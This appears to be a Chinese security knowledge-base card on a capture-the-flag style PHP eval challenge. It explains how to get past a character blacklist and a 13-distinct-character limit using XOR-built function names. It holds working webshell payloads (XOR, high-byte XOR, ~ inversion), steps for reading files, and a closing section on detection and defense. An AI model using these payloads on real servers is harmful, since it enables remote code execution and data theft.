---
id: web-php-rce-count-chars-distinct-char-limit-xor-minimal-alphabet-payload
title: count_chars 字符种类数 ≤13 + eval 黑名单下的 PHP 异或 webshell：!!a 布尔算术造数字、trim 整数转串、共享字母 XOR 压缩字符集，含多级异或/高字节异或/取反变体
type: scenario
domain: web
path: web/php/rce
technique: php-eval-count-chars-distinct-limit-xor-minimal-alphabet-payload
tags:
- php
- rce
- eval
- webshell
- xor
- waf-bypass
- char-blacklist
- count-chars
- no-alnum
- minimal-alphabet
- bitwise
- trim
- chr
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1298
  verified_at: '2026-12-15T08:03:24+08:00'
  notes: 已对照原文全文与6张图核对：两道过滤正则/ count_chars(strtolower,3)>0xd、get_defined_functions 筛出15个存活函数(brtrim/trim/ltrim/chr/link/unlink/tan/atan/atanh/tanh/intval/mail/min/max/bcmul)、!!@a 布尔算术、trim 整数转串、异或表与 AYAYYRY^1110746=phpinfo、在原文中为13种字符(图04 int(13)+phpinfo)、多级异或 qiqhnin^iiiiibi^hhhhimh=phpinfo(图05 int(10))、%ff 高字节异或、~%8F%97%8F%96%91%99%90(图06 int(10))、PHP 7.1.26 环境，均一致。已修正卡片错字：数字串 1101746→1110746（共7处，原文为 1110746，按位异或验算一致）。原文未给受影响版本标注（PHP 7.1.26 为环境），未设 affected_versions；无 CVE；dedup 仅自匹配，其余候选为不同黑名单/异或场景非同链，dedup_review 成立；无 sources；标题/别名/正文/notes 无赛事名；未复跑。
url: /docs/web/php/rce/web-php-rce-count-chars-distinct-char-limit-xor-minimal-alphabet-payload/
draft: false
kb_aliases:
- php 异或 webshell
- count_chars 限制绕过
- 字符种类限制 PHP 异或马
- 最少字符集 PHP payload
- '!!a 布尔算术构造数字'
- trim 整数转字符串异或
- AYAYYRY 异或 phpinfo
- 无数字 PHP payload
---

## 一句话结论

当 `eval($_GET['_'])` 前同时有「字符黑名单正则」和「`strlen(count_chars(strtolower($_), 0x3)) > 0xd` 即字符种类数 ≤13」两道限制时，可以用 `!!@a`（未定义常量 `a` → 字符串 → 布尔 true → 算术 1）堆出任意数字、用 `**` 幂与 `+` 凑出大整数、用 `trim(整数)` 把整数转成十进制数字串，再与共享字母（如 `AYAYYRY`）做 `^` 字符串异或得到 `phpinfo` 等函数名，整段 payload 只用到 13 种字符并调用 `(...)()` 执行；变体包括多级异或（`qiqhnin^iiiiibi^hhhhimh`）、`%ff` 高字节异或（`print_r ^ 0xff`）与 `~` 取反高字节 payload。

## 原理

- **过滤一（字符黑名单）**：`preg_match('/[\x00- 0-9\'"`$&.,|[{_defgops\x7F]+/i', $_)` 禁掉 \x00–\x20（含空格）、数字 0-9、引号/反引号、`$ & . , | [ { _`、字母 `d e f g o p s`（不区分大小写）与 \x7F。可用运算符只剩 `! + - * / < > ? = : @ ^ % ( ) ;` 等。
- **过滤二（字符种类数）**：`count_chars($str, 3)` 返回「用到的所有不同字符」组成的字符串，`strtolower` 先做 ASCII 小写化，所以 `strlen(...) > 0xd` 限制整段 payload 不同字符（大小写合并）不得超过 13 种。这挡住了直接拼写函数名的做法，也迫使 XOR 的两侧尽量复用字母。
- **可用函数自查**：原文用 `get_defined_functions()['internal']` 套同样的两道过滤，得到 15 个存活内置函数：`bcmul rtrim trim ltrim chr link unlink tan atan atanh tanh intval mail min max`。其中 `chr` 与 `trim` 最有用（函数名不含黑名单字母）。
- **!!@a 造数字**：`@a` 是未定义常量，PHP 7 里当字符串 `"a"` 并产生 Notice（`@` 抑制）；`!@a` = false、`!!@a` = true；布尔参与算术时 true→1、false→0，于是 `!!@a + !!@a` = 2，`(!!@a+!!@a)**(…十几次…)` 可写出 $2^{20}$、$2^{15}$ 等 2 的幂，再求和得到任意十进制整数（不经任何数字字面量）。
- **trim 把整数变成字符串**：`trim($int)` 在没有第二参数时去掉空白，PHP 会先把 int 转成十进制字符串，结果就是该整数的数字串（如 `trim(1110746)` = `"1110746"`）；从而把「用布尔算术造出的数」当作字符串参与异或——绕开引号与数字双禁。
- **字符串异或造名字**：`$a ^ $b` 两者皆为字符串时按字节做 ASCII 异或，结果仍是字符串。先查/算「目标字符 = 字母 ^ 数字」表：`p = A^1|B^2|C^3|H^8|I^9`，`h = Q^9|X^0|Y^1|Z^2`，`i = Q^8|X^1|Y^0|Z^3`，`n = V^8|W^9|X^6|Y^7|Z^4`，`f = Q^7|R^4|T^2|U^3|V^0|W^1`，`o = V^9|W^8|X^7|Y^6|Z^5`；全选与其余字符共享的字母/数字组合，可得 `phpinfo` = `AYAYYRY ^ 1110746`（`@phpinfo ^ "1111415"` 得 `AYAXZWZ` 是反方向演示）。
- **为什么能过两个过滤**：payload 里所有数字都由 `!!a+!!a` 算出，所有字母都在 `A/Y/R`（未定义常量名，`@` 抑制 Notice）与 `trim/` 里的 `t i m` 中复用，引号、点号、`$`、下划线都没出现；整段只用到 `a y r t i m ! + * ( ) ^ ;` 共 13 种字符（`strtolower` 后），恰好卡在 ≤13。URL 中 `+` 需编码为 `%2B`（否则被解码成空格）。
- **执行**：`(表达式)()` —— PHP 允许对返回字符串的表达式直接加括号调用，求出 `phpinfo` 等函数名后即调用。

## 触发条件

- 用户输入进入 `eval()`/`assert()`，且前置过滤是「字符黑名单 + `count_chars` 字符种类数上限」这类组合（或类似的字母数字/字符集限制）。
- PHP 7.x（未定义常量按字符串处理并可用 `@` 抑制 Notice；PHP 8 未定义常量直接抛 Error，此路不通；`(expr)()` 动态函数调用可用）。
- 黑名单未禁掉 `^`、`!`、`+`、`*`、`@`、括号等运算符；`trim`、`chr` 等存活函数未被 disable_functions 禁用。
- 能提交 URL 参数（`+` 要做 URL 编码）且传入的字节在服务端不被额外转义。

## 利用步骤

1. 读源码确认两道过滤：黑名单正则（禁 `\x00-\x20 0-9 ' " ` $ & . , | [ { _ d e f g o p s \x7F`）与 `strlen(count_chars(strtolower($_),0x3)) <= 0xd`；用 `get_defined_functions()['internal']` + 同规则筛出可用函数（原文剩 bcmul/rtrim/trim/ltrim/chr/link/unlink/tan/atan/atanh/tanh/intval/mail/min/max）。
2. 构造数字原语：`!!@a` 为 1，`!!@a+!!@a` 为 2；`(!!@a+!!@a)**(N 个 !!@a 相加)` 得 2 的幂；把目标十进制数的二进制分解为 2 的幂之和，用 `+` 连接即可写出任意整数（如 `trim(1110746)` 对应 `"1110746"` 这串字符）。
3. 查异或表，为 `phpinfo` 每个字符选一个共享字母 ^ 数字的组合，使字母只用 A/Y/R、数字来自 trim 的结果：`p=A^1, h=Y^1, p=A^1, i=Y^0, n=Y^7, f=R^4, o=Y^6` → `AYAYYRY ^ "1110746"`。
4. 写整段 payload：`(AYAYYRY^trim(((((!!a+!!a))**…)+…)))();`，确保 `strtolower` 后不同字符 ≤13（原文为 13：`a y r t i m ! + * ( ) ^ ;`）；提交时把 `+` 编码为 `%2B`。
5. 访问 `/index.php?_=<payload>`（原文用 `?_(` 形式），页面出现 phpinfo 即验证成功；再用同样方法构造 `var_dump(scandir(getcwd()));` 与 `var_dump(file_get_contents(end(scandir(getcwd()))));` 读取目录与目标文件（如 `n0t_a_flAg_FiLe_dONT_rE4D_7hIs.txt`）。
6. 若单次异或不够用，换「多级异或」：三段字符串 XOR 每个字符重复使用少量字母（`qiqhnin^iiiiibi^hhhhimh` = `phpinfo`，只 10 种字符）；或高字节异或 `((%ff..)^(%8f..))`；或 `~%8F%97%8F%96%91%99%90`（`~` 取反高字节，PHP 7 可用）直接得 `phpinfo`。

## PoC

```php
<?php
// 原始靶题（PHP 7.x）：
// highlight_file(__FILE__);
// $_ = @$_GET['_'];
// if ( preg_match('/[\x00- 0-9\'"`$&.,|[{_defgops\x7F]+/i', $_) ) die('rosé will not do it');
// if ( strlen(count_chars(strtolower($_), 0x3)) > 0xd ) die('you are so close, omg');
// eval($_);
```

```text
# 数字原语（无数字字面量）
!!@a + !!@a                              // 2 (true + true)
(!!@a+!!@a)**(!!@a+!!@a+...+!!@a)        // 2^n

# 异或表（节选，低位 = 字母, 高位 = 数字字符）
p: A^1 | B^2 | C^3 | H^8 | I^9
h: Q^9 | X^0 | Y^1 | Z^2
i: Q^8 | X^1 | Y^0 | Z^3
n: V^8 | W^9 | X^6 | Y^7 | Z^4
f: Q^7 | R^4 | T^2 | U^3 | V^0 | W^1
o: V^9 | W^8 | X^7 | Y^6 | Z^5
# => AYAYYRY ^ "1110746" == "phpinfo"

# 最终 payload 形态（提交前 + → %2B）
(AYAYYRY^trim(((((!!a+!!a))**((!!a+!!a+...(20 次))))+... )))();
```

```php
// 变体 1：多级异或（只 10 种字符）
(qiqhnin^iiiiibi^hhhhimh)();   // phpinfo()

// 变体 2：高字节异或（%xx 经 URL 解码为单字节）
print_r  ^ 0xff -> 0x8f8d96918ba08d   => ((%ff%ff%ff%ff%ff%ff%ff)^(%8f%8d%96%91%8b%a0%8d))
scandir  ^ 0xff -> 0x8c9c9e919b968d   => ((%ff%ff%ff%ff%ff%ff%ff)^(%8c%9c%9e%91%9b%96%8d))
.        ^ 0xff -> 0xd1               => ((%ff)^(%d1))

// 变体 3：~ 取反高字节（PHP 7）
(~%8F%97%8F%96%91%99%90)();  // phpinfo()
```

说明：PoC 为原文 payload 的结构化摘录（完整大整数表达式由 `!!a+!!a` 拼出，原文篇幅极长不全文抄录）；原文在 PHP 7.1.26 环境实测通过，未在本机复跑。

## 变体与关联

- 变体：字符种类上限这道过滤的本质是「让可用字母表极小」，解法是共享字母表——把目标字符串按位拆成「一个共享字母串 ^ 一个数字串（由 trim 造）」或「多个重复字母串异或」；换成任意受限字母集都可用同法求异或表。
- 变体：高字节异或（`^0xff` 类：两边都是 \x80-\xff 的非 ASCII 字节，绕过字符黑名单）；`~` 取反高字节（p牛无字母数字 webshell 提高篇风格）；自增/位或等其他无字母数字构造法见关联卡。
- 关联：[[web-php-rce-no-alnum-xor-encoded-string-construction]]（异或构造 assert/_POST 的 `%XX ^ 符号` 经典写法）、[[web-php-rce-no-alnum-bitwise-not-chinese-char]]、[[web-php-rce-no-alnum-bitwise-or-string-construction]]、[[web-php-rce-no-alnum-self-increment-variable-function]]、[[web-php-rce-no-alnum-variable-variable-xor-short-webshell]]（长度受限短异或马）、[[web-php-rce-eval-char-blacklist-base-convert-chr-construction]]（base_convert+chr 构造）。
- 边界：PHP 8 未定义常量不再当字符串（`!!@a` 路线失效）；黑名单若同时禁 `^`/`!`/`+`/`*`/括号则失效；`trim`/`chr` 等函数被 disable_functions 禁用需替换；`count_chars` 上限更小会进一步压缩可用字符集。

## 检测与防御

- 检测：请求参数中出现 `!!`、`**`、`@` 未定义常量、`trim(` 套大整数、`^` 串联、`%2B`/`%5E` 密集等特征；`count_chars` 过滤本身可记录被拦截输入（如 payload 只含极少数不同字符却调用圆括号）；关注 eval 输入中 `(...)()` 表达式调用形态。
- 防御：不要用 `eval` 执行用户输入；字符黑名单 + 字符种类数限制不是安全边界（黑名单必可绕）；用白名单/结构化解析；`disable_functions` 禁用 trim/chr/scandir 等高危原语；部署 RASP/WAF 规则覆盖布尔算术与字符串异或混淆；及时升级到 PHP 8 以关闭 `!!@a`/未定义常量路线。
